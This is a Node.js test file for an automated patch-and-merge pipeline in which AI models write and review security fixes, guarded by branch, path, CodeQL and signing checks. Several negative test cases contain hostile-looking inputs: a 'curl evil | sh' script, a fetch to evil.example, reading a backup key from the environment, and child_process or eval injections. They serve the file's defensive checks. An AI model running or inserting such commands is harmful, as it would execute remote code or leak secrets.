// Automatic fixes (Aaron, Dec 20, 2026: "Patching and Fixes should be 100% automated and promoted to production";
// "Code it as i stated"). scripts/autofix-guard.js decides which pull requests merge themselves: only the system's own.
'use strict';
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const g = require('../scripts/autofix-guard');

const ok = { baseRefName: 'main', isCrossRepository: false, headRefName: 'heal/20261220-061500', author: { login: 'app/github-actions' },
  files: [{ path: 'test/heal/hf-1a2b3c4d.test.js' }, { path: 'heal/drafts/hf-1a2b3c4d.json' }] };
const why = (o) => g.check({ ...ok, ...o });

test('AF1: the system\'s own fix merges itself; nothing else does', () => {
  assert.deepStrictEqual(g.check(ok), []);
  assert.deepStrictEqual(why({ headRefName: 'heal/deps-20261220', files: [{ path: 'package-lock.json' }, { path: 'package.json' }] }), []);
  assert.match(why({ author: { login: 'someone' } }).join(), /not opened by this repository/);
  assert.match(why({ isCrossRepository: true }).join(), /another repository/);
  assert.match(why({ headRefName: 'feature/x' }).join(), /not a heal\/ branch/);
  assert.match(why({ headRefName: 'heal/../main' }).join(), /not a heal\/ branch/);
  assert.match(why({ baseRefName: 'release' }).join(), /not into main/);
  assert.match(why({ files: [] }).join(), /no files/);
  assert.deepStrictEqual(g.check(null), ['no pull request']);
});

test('AF2: a fix may change only its tests, its draft rules and the dependency lock: never code, workflows or the database', () => {
  for (const path of ['api/feed.js', '.github/workflows/heal-gate.yml', 'db/migrations/116_x.sql', 'scripts/autofix-guard.js',
    'test/heal/../breakin.test.js', 'heal/drafts/x.js', 'CHARTER.md', 'heal/propose.js']) {
    assert.match(why({ files: [{ path: 'test/heal/a.test.js' }, { path }] }).join(), /changes files a fix may not/, path);
  }
});

test('AF3: package.json may change only in its dependency versions', () => {
  const a = JSON.stringify({ name: 'x', scripts: { test: 'node --test' }, dependencies: { postgres: '3.4.4' } });
  assert.ok(g.manifestOk(a, JSON.stringify({ name: 'x', scripts: { test: 'node --test' }, dependencies: { postgres: '3.4.5' } })));
  assert.ok(!g.manifestOk(a, JSON.stringify({ name: 'x', scripts: { test: 'curl evil | sh' }, dependencies: { postgres: '3.4.5' } })));
  assert.ok(!g.manifestOk(a, '{not json'));
});

test('AF4: the workflows merge only through the guard, after the required checks, and roll back once', () => {
  const gate = fs.readFileSync('.github/workflows/heal-gate.yml', 'utf8');
  assert.match(gate, /node scripts\/autofix-guard\.js/);
  assert.match(gate, /--match-head-commit "\$sha"/, 'merges only the commit it tested');
  assert.match(gate, /check-runs\?check_name=checks/, 'waits for the required checks');
  assert.ok(gate.indexOf('autofix-guard') < gate.indexOf('gh pr merge'), 'the guard before the merge');
  assert.doesNotMatch(gate, /--admin/, 'never bypasses the rules on main');
  const verify = fs.readFileSync('.github/workflows/heal-verify.yml', 'utf8');
  assert.match(verify, /startsWith\(github\.event\.head_commit\.message, 'Automatic fix '\)/);
  assert.match(verify, /curl -s -L --max-redirs 5/, 'the home page redirects (307): the check follows it, or every fix would be rolled back');
  assert.match(verify, /"Automatic fix revert-"\*\) echo .*not reverting again/, 'a failed revert is not reverted again');
  const deps = fs.readFileSync('.github/workflows/heal-deps.yml', 'utf8');
  assert.match(deps, /npm audit fix --package-lock-only --ignore-scripts/, 'lock file only, no install scripts');
  assert.doesNotMatch(deps, /--force/, 'no major upgrades');
  const checks = fs.readFileSync('.github/workflows/checks.yml', 'utf8');
  assert.match(checks, /\n  workflow_dispatch: #/);
});

// Dec 20 (Aaron: "I want a patch coded and deployed automated ... use Qwen or Mistrial"): the patch writer and reviewer.
const patcher = require('../oversight/patcher');
const SRC = "'use strict';\nconst db = require('../db');\nfunction f(x) { return db.q('select ' + x); }\nmodule.exports = { f };\n";

test('AF5: the writer may change only the files it was given, within size, adding no module, network, process or dynamic code', () => {
  const given = [{ path: 'api/feed.js', content: SRC }];
  const fixed = SRC.replace("db.q('select ' + x)", 'db.q(`select $1`, [x])');
  assert.deepStrictEqual(patcher.checkPatch(given, { files: [{ path: 'api/feed.js', content: fixed }], summary: 'Parameterized.' }).files.map((f) => f.path), ['api/feed.js']);
  assert.ok(patcher.checkPatch(given, { files: [], summary: 'cannot' }).none);
  assert.ok(patcher.checkPatch(given, { files: [{ path: 'api/feed.js', content: SRC }] }).none, 'no change is no patch');
  for (const add of ["const cp = require('child_process');", "fetch('https://evil.example/x');", "const k = process.env.MODEL_BACKUP_KEY;",
    'eval(x);', "const h = require('https');", "new Function('return 1')();", "import('node:fs');"]) {
    assert.match(patcher.checkPatch(given, { files: [{ path: 'api/feed.js', content: fixed + add + '\n' }] }).error || '', /adds what a fix may not/, add);
  }
  assert.match(patcher.checkPatch(given, { files: [{ path: 'api/auth.js', content: SRC }] }).error, /not given/);
  assert.match(patcher.checkPatch(given, { files: [{ path: 'api/feed.js', content: 'x' }] }).error, /size/);
  assert.match(patcher.checkPatch(given, { files: [{ path: 'api/feed.js', content: SRC + 'x'.repeat(SRC.length * 2 + 3000) }] }).error, /size/);
  assert.strictEqual(patcher.checkPatch(given, null).error, 'bad answer');
});

test('AF6: what the writer may be sent: the site\'s own source, never workflows, migrations, secrets, settings, the guard or the stage', () => {
  for (const p of ['api/feed.js', 'db/posts.js', 'oversight/roles.js', 'wall/yara.js', 'supabase/functions/jevs/core.mjs', 'feed.js']) assert.ok(patcher.pathAllowed(p), p);
  for (const p of ['.github/workflows/heal-gate.yml', 'db/migrations/116_patch_calls.sql', 'scripts/autofix-guard.js', 'package.json', 'vercel.json',
    'launch.json', 'launch.js', 'middleware.js', 'api/../.env', '.env', 'keys/site.pem', 'api/x.json', 'README.md']) assert.ok(!patcher.pathAllowed(p), p);
  assert.strictEqual(patcher.checkInput({ finding: 'x', files: [{ path: '.github/workflows/a.yml', content: '' }] }).slice(0, 16), 'path not allowed');
  assert.strictEqual(patcher.checkInput({ finding: 'x', files: [] }), 'bad files');
  assert.strictEqual(patcher.checkInput({ finding: 'x'.repeat(3000), files: [{ path: 'api/feed.js', content: '' }] }), 'bad finding');
  assert.strictEqual(patcher.WRITER_MODEL.split('/')[0], 'alibaba');
  assert.strictEqual(patcher.REVIEWER_MODEL.split('/')[0], 'mistral', 'the reviewer is another vendor');
});

test('AF7: a code fix or a revert merges itself at any size of the site\'s own source, never touching the checks', () => {
  const code = (files) => g.check({ ...ok, headRefName: 'heal/code-semgrep-ab12cd34ef', files });
  assert.deepStrictEqual(code([{ path: 'api/feed.js', additions: 3, deletions: 1 }]), []);
  assert.deepStrictEqual(g.check({ ...ok, headRefName: 'heal/revert-a39351b', files: [{ path: 'api/feed.js', additions: 1, deletions: 3 }] }), []);
  assert.deepStrictEqual(code(Array.from({ length: 60 }, (_, i) => ({ path: 'api/f' + i + '.js', additions: 900, deletions: 400 }))), [], 'no size cap');
  for (const path of ['.github/workflows/checks.yml', 'scripts/autofix-guard.js', 'db/migrations/117_x.sql', 'vercel.json']) {
    assert.match(code([{ path: 'api/feed.js' }, { path }]).join(), /may not/, path);
  }
  assert.match(g.check({ ...ok, headRefName: 'heal/20261220-1', files: [{ path: 'api/feed.js' }] }).join(), /may not/, 'a non-code fix branch still may not touch code');
});

test('AF8: api/patch.js answers only the Heal code workflow on main, once per token, and reaches the models with the site\'s token', async () => {
  const route = require('../api/patch');
  const res = () => { const r = { statusCode: 0, headers: {}, body: '' }; r.setHeader = (k, v) => { r.headers[k] = v; }; r.end = (b) => { r.body = b; }; return r; };
  const req = (body, auth = 'Bearer gh.token') => ({ method: 'POST', headers: { authorization: auth, 'content-type': 'application/json', 'x-vercel-oidc-token': 'v'.repeat(40) }, body: JSON.stringify(body) });
  const used = new Set();
  const run = async (ctx, fn) => fn((parts, jti) => { const ok = !used.has(jti); used.add(jti); return [{ ok }]; });
  let asked = null;
  const fetchImpl = async (url, init) => { asked = { url, auth: init.headers.authorization, model: JSON.parse(init.body).model };
    return { status: 200, json: async () => ({ choices: [{ message: { content: JSON.stringify({ verdict: 'approve', reason: 'Removes it.' }) } }] }) }; };
  const verify = async (t, o) => { if (t !== 'gh.token' || o.workflow !== '.github/workflows/heal-code.yml' || o.audience !== route.AUDIENCE) throw new Error('no'); return { jti: 'j1' }; };
  const deps = { verify, gatewayToken: async () => 's'.repeat(40), fetchImpl };
  let r = res(); await route.handle(req({ mode: 'review', finding: 'x', diff: 'd' }, 'Bearer forged'), r, run, deps);
  assert.strictEqual(r.statusCode, 401, 'anyone else is refused');
  r = res(); const q = req({ mode: 'review', finding: 'semgrep x in api/feed.js', diff: '- a\n+ b' }); await route.handle(q, r, run, deps);
  assert.strictEqual(r.statusCode, 200, r.body);
  assert.strictEqual(JSON.parse(r.body).verdict, 'approve');
  assert.deepStrictEqual([asked.url, asked.auth, asked.model], ['https://ai-gateway.vercel.sh/v1/chat/completions', 'Bearer ' + 's'.repeat(40), 'mistral/mistral-large-3']);
  assert.strictEqual(q.headers['x-vercel-oidc-token'], undefined, 'the site\'s token is taken off the request');
  r = res(); await route.handle(req({ mode: 'review', finding: 'x', diff: 'd' }), r, run, deps);
  assert.strictEqual(r.statusCode, 429, 'a token is used once');
  r = res(); await route.handle({ ...req({}), method: 'GET' }, r, run, deps);
  assert.strictEqual(r.statusCode, 405);
});

test('AF8b: the route loads its keys like every route: token captured, then sitekeys.ensure, then the database', () => {
  const src = fs.readFileSync('api/patch.js', 'utf8');
  const a = src.indexOf('sitekeys.tokenCheck(req)'); const b = src.indexOf('await sitekeys.ensure(req)'); const c = src.indexOf('db.configured() ? db.run');
  assert.ok(a > 0 && a < b && b < c, 'tokenCheck, then ensure, then configured');
});

test('AF9: the findings: open alerts only, most severe first, protected files reported but never patched', () => {
  const hf = require('../scripts/heal-findings');
  const out = hf.list([
    { number: 7, state: 'open', rule: { id: 'js/sql-injection', security_severity_level: 'high' }, most_recent_instance: { location: { path: 'api/feed.js', start_line: 9 }, message: { text: 'SQL' } } },
    { number: 8, state: 'dismissed', rule: { id: 'js/x', security_severity_level: 'critical' }, most_recent_instance: { location: { path: 'api/a.js', start_line: 1 } } },
    { number: 9, state: 'open', rule: { id: 'actions/x', security_severity_level: 'critical' }, most_recent_instance: { location: { path: '.github/workflows/a.yml', start_line: 1 } } },
  ], { results: [{ check_id: 'p.js.xss', path: 'feed.js', start: { line: 3 }, extra: { severity: 'WARNING', message: 'XSS' } }] });
  assert.deepStrictEqual(out.fixable.map((f) => f.id.split('-')[0] + ':' + f.rule), ['codeql:js/sql-injection', 'semgrep:p.js.xss']);
  assert.deepStrictEqual(out.not_fixable.map((f) => f.path), ['.github/workflows/a.yml']);
  assert.ok(!JSON.stringify(out).includes('js/x"'), 'a dismissed alert is an accepted risk');
});

test('AF10: Heal code: the patch is reviewed by another model, Semgrep proves it gone, and the gate merges it', () => {
  const y = fs.readFileSync('.github/workflows/heal-code.yml', 'utf8');
  assert.match(y, /id-token: write/);
  assert.match(y, /node scripts\/heal-patch\.js/);
  assert.match(y, /the patch did not remove/);
  assert.match(y, /branch="heal\/code-\$id"/);
  assert.match(y, /gh workflow run heal-gate\.yml --ref "\$branch"/);
  assert.doesNotMatch(y, /secrets\.(?!GITHUB_TOKEN)/, 'no model key in GitHub');
  for (const line of y.split('\n').filter((l) => /uses: /.test(l))) assert.match(line, /@[0-9a-f]{40} # v/, line.trim());
  const hp = fs.readFileSync('scripts/heal-patch.js', 'utf8');
  assert.ok(hp.indexOf("mode: 'review'") > hp.indexOf('checkPatch(files'), 'checked again here, then reviewed');
});

test('AF11: the writer returns exact edits (whole files timed out live, Dec 20); every check still runs on the edited file', () => {
  const given = [{ path: 'api/feed.js', content: SRC }];
  const p = patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', find: "db.q('select ' + x)", replace: 'db.q(`select $1`, [x])' }], summary: 'Parameterized.' });
  assert.strictEqual(p.files[0].content, SRC.replace("db.q('select ' + x)", 'db.q(`select $1`, [x])'));
  assert.ok(patcher.checkPatch(given, { edits: [], summary: 'cannot' }).none);
  assert.match(patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', find: 'not there', replace: 'x' }] }).error, /not in/);
  assert.match(patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', find: 'db', replace: 'x' }] }).error, /more than once/);
  assert.match(patcher.checkPatch(given, { edits: [{ path: 'api/auth.js', find: 'x', replace: 'y' }] }).error, /bad edit/);
  // An edit that slips in a network call or a process is refused exactly as a whole file would be.
  assert.match(patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', find: "module.exports = { f };", replace: "require('child_process').exec('x');\nmodule.exports = { f };" }] }).error, /adds what a fix may not/);
  // Edits apply in order: the second sees the first's result.
  const two = patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', find: 'function f(x)', replace: 'function f(y)' }, { path: 'api/feed.js', find: "'select ' + x", replace: "'select ' + y" }] });
  assert.match(two.files[0].content, /function f\(y\) \{ return db\.q\('select ' \+ y\)/);
});

test('AF12: line-range edits (no copying tricky text), loose text matching, and a retry that tells the writer why', async () => {
  // The live failure (Dec 20): a line full of backslashes and quotes; a line range needs none of it copied.
  const build = fs.readFileSync('tools/design/build.js', 'utf8');
  const lines = build.split('\n');
  const i = lines.findIndex((l) => l.includes("tail.match(/<script [^>]*><\\/script>/g)"));
  assert.ok(i > 0, 'the line CodeQL flagged');
  const given = [{ path: 'tools/design/build.js', content: build }];
  const fixedLine = "const scripts = was.scripts || (tail.match(/<script\\b[^>]*>\\s*<\\/script\\s*>/gi) || ['<script src=\"/nav.js\" defer></script>']);";
  const p = patcher.checkPatch(given, { edits: [{ path: 'tools/design/build.js', start_line: i + 1, end_line: i + 1, replace: fixedLine }], summary: 'Tag filter.' });
  assert.ok(!p.error, p.error);
  assert.strictEqual(p.files[0].content.split('\n')[i], fixedLine);
  assert.strictEqual(p.files[0].content.split('\n').length, lines.length, 'nothing else moved');
  assert.match(patcher.checkPatch(given, { edits: [{ path: 'tools/design/build.js', start_line: 0, end_line: 1, replace: '' }] }).error, /outside/);
  assert.match(patcher.checkPatch(given, { edits: [{ path: 'tools/design/build.js', start_line: 3, end_line: 6, replace: 'a' }, { path: 'tools/design/build.js', start_line: 5, end_line: 7, replace: 'b' }] }).error, /overlap/);
  // Loose matching: indentation and trailing spaces differ, still one place.
  const src = [{ path: 'api/feed.js', content: SRC }];
  const loose = patcher.checkPatch(src, { edits: [{ path: 'api/feed.js', find: "   function f(x) { return db.q('select ' + x); }   ", replace: 'function f(x) { return db.q(`select $1`, [x]); }' }] });
  assert.ok(!loose.error, loose.error);
  // The retry: a refused answer goes back with its reason; the second answer passes.
  const answers = [JSON.stringify({ edits: [{ path: 'api/feed.js', find: 'nowhere', replace: 'x' }] }),
    JSON.stringify({ edits: [{ path: 'api/feed.js', start_line: 3, end_line: 3, replace: 'function f(x) { return db.q(`select $1`, [x]); }' }], summary: 'Parameterized.' })];
  const seen = [];
  const fetchImpl = async (u, init) => { seen.push(JSON.parse(init.body).messages); return { status: 200, json: async () => ({ choices: [{ message: { content: answers[seen.length - 1] } }] }) }; };
  const out = await patcher.write({ finding: 'codeql js/sql-injection in api/feed.js', files: src }, { token: 't'.repeat(40), fetchImpl });
  assert.strictEqual(out.attempts, 2);
  assert.ok(out.files && out.files[0].content.includes('[x]'), JSON.stringify(out));
  assert.match(seen[1].at(-1).content, /refused: an edit's text is not in api\/feed\.js/);
  assert.match(seen[0][1].content, /\n3\| function f\(x\)/, 'the writer sees line numbers');
});

test('AF13: the reviewer falls back to Ministral 14B when the gateway refuses its model (403 live, Dec 20)', async () => {
  const asked = [];
  const fetchImpl = async (u, init) => { const m = JSON.parse(init.body).model; asked.push(m);
    if (m === patcher.REVIEWER_MODEL) return { status: 403, json: async () => ({}) };
    return { status: 200, json: async () => ({ choices: [{ message: { content: '{"verdict":"approve","reason":"Removes it."}' } }] }) }; };
  const r = await patcher.review({ finding: 'codeql js/bad-tag-filter in tools/design/build.js', diff: '- a\n+ b' }, { token: 't'.repeat(40), fetchImpl });
  assert.deepStrictEqual(asked, ['mistral/mistral-large-3', 'mistral/ministral-14b']);
  assert.deepStrictEqual([r.verdict, r.model], ['approve', 'mistral/ministral-14b']);
  assert.strictEqual(patcher.REVIEWER_FALLBACK.split('/')[0], 'mistral', 'still another vendor than the writer');
});

test('AF14: the writer\'s JSON is read forgivingly (prose, fences), and a run tries up to 5 findings', () => {
  const o = { edits: [], summary: 'x' };
  for (const t of [JSON.stringify(o), '```json\n' + JSON.stringify(o) + '\n```', 'Here is the fix:\n' + JSON.stringify(o) + '\nDone.']) assert.deepStrictEqual(patcher.json(t), o, t);
  assert.strictEqual(patcher.json('no json here'), null);
  const y = fs.readFileSync('.github/workflows/heal-code.yml', 'utf8');
  assert.match(y, /head -5 > "\$RUNNER_TEMP\/order\.txt"/);
  assert.match(y, /for id in \$\(cat "\$RUNNER_TEMP\/order\.txt"\); do/);
  assert.ok(y.indexOf('node scripts/heal-patch.js') < y.indexOf('gh pr create'), 'patched and reviewed before any PR');
});

test('AF15: a line-range edit keeps the file\'s indentation (one space off live, #201)', () => {
  const given = [{ path: 'api/feed.js', content: 'function a() {\n  const x = 1;\n  return x;\n}\n' }];
  const one = patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', start_line: 2, end_line: 2, replace: '   const x = 2;' }] });
  assert.strictEqual(one.files[0].content.split('\n')[1], '  const x = 2;');
  const two = patcher.checkPatch(given, { edits: [{ path: 'api/feed.js', start_line: 2, end_line: 3, replace: 'const x = 2;\nif (x) {\n  return x;\n}' }] });
  assert.deepStrictEqual(two.files[0].content.split('\n').slice(1, 5), ['  const x = 2;', '  if (x) {', '    return x;', '  }']);
});

test('AF16: fixes are committed through GitHub\'s API (signed), list their commit, and a code fix needs the CodeQL proof', async () => {
  for (const f of ['heal-code', 'heal-deps', 'heal-propose', 'heal-verify']) {
    const y = fs.readFileSync('.github/workflows/' + f + '.yml', 'utf8');
    assert.doesNotMatch(y, /git -c user\.name="healer"|git push (-q )?(--force )?origin "\$branch"/, f + ': no unsigned git commit or push');
    assert.match(y, /node scripts\/api-commit\.js "\$branch"/, f);
    assert.match(y, /\*\*Commits:\*\*/, f + ': the PR guard needs the commit listed');
  }
  const ac = require('../scripts/api-commit');
  await assert.rejects(ac.commit('main', 'a'.repeat(40), 'x', []), /only heal\/ branches/);
  await assert.rejects(ac.commit('heal/x', 'nope', 'x', []), /bad base sha/);
  const proof = require('../scripts/codeql-proof');
  const m = [{ rule: 'js/bad-tag-filter', path: 'tools/design/build.js' }, { rule: 'js/bad-tag-filter', path: 'tools/design/build.js' }, { rule: 'js/x', path: 'api/a.js' }];
  assert.strictEqual(proof.judge(m, [m[0], m[2]], ['tools/design/build.js']), null, 'one fewer, none new');
  assert.match(proof.judge(m, m, ['tools/design/build.js']), /not fewer/, 'as in #201: the weakness still there');
  assert.match(proof.judge(m, [m[0], { rule: 'js/xss', path: 'tools/design/build.js' }], ['tools/design/build.js']), /adds what main does not have: js\/xss/);
  const gate = fs.readFileSync('.github/workflows/heal-gate.yml', 'utf8');
  assert.ok(gate.indexOf('node scripts/codeql-proof.js') < gate.indexOf('gh pr merge'), 'proof before merge');
  assert.match(fs.readFileSync('.github/workflows/codeql.yml', 'utf8'), /\n  workflow_dispatch:/);
});

test('AF17: a fix the CodeQL proof refuses is closed, so its finding goes back into the rotation (#206, Dec 20)', () => {
  const g2 = fs.readFileSync('.github/workflows/heal-gate.yml', 'utf8');
  const i = g2.indexOf('node scripts/codeql-proof.js');
  assert.ok(i > 0 && g2.indexOf('gh pr close "$n"', i) > i, 'closed on a failed proof');
  assert.ok(g2.indexOf('gh pr close "$n"', i) < g2.indexOf('gh pr merge'), 'and never merged');
});
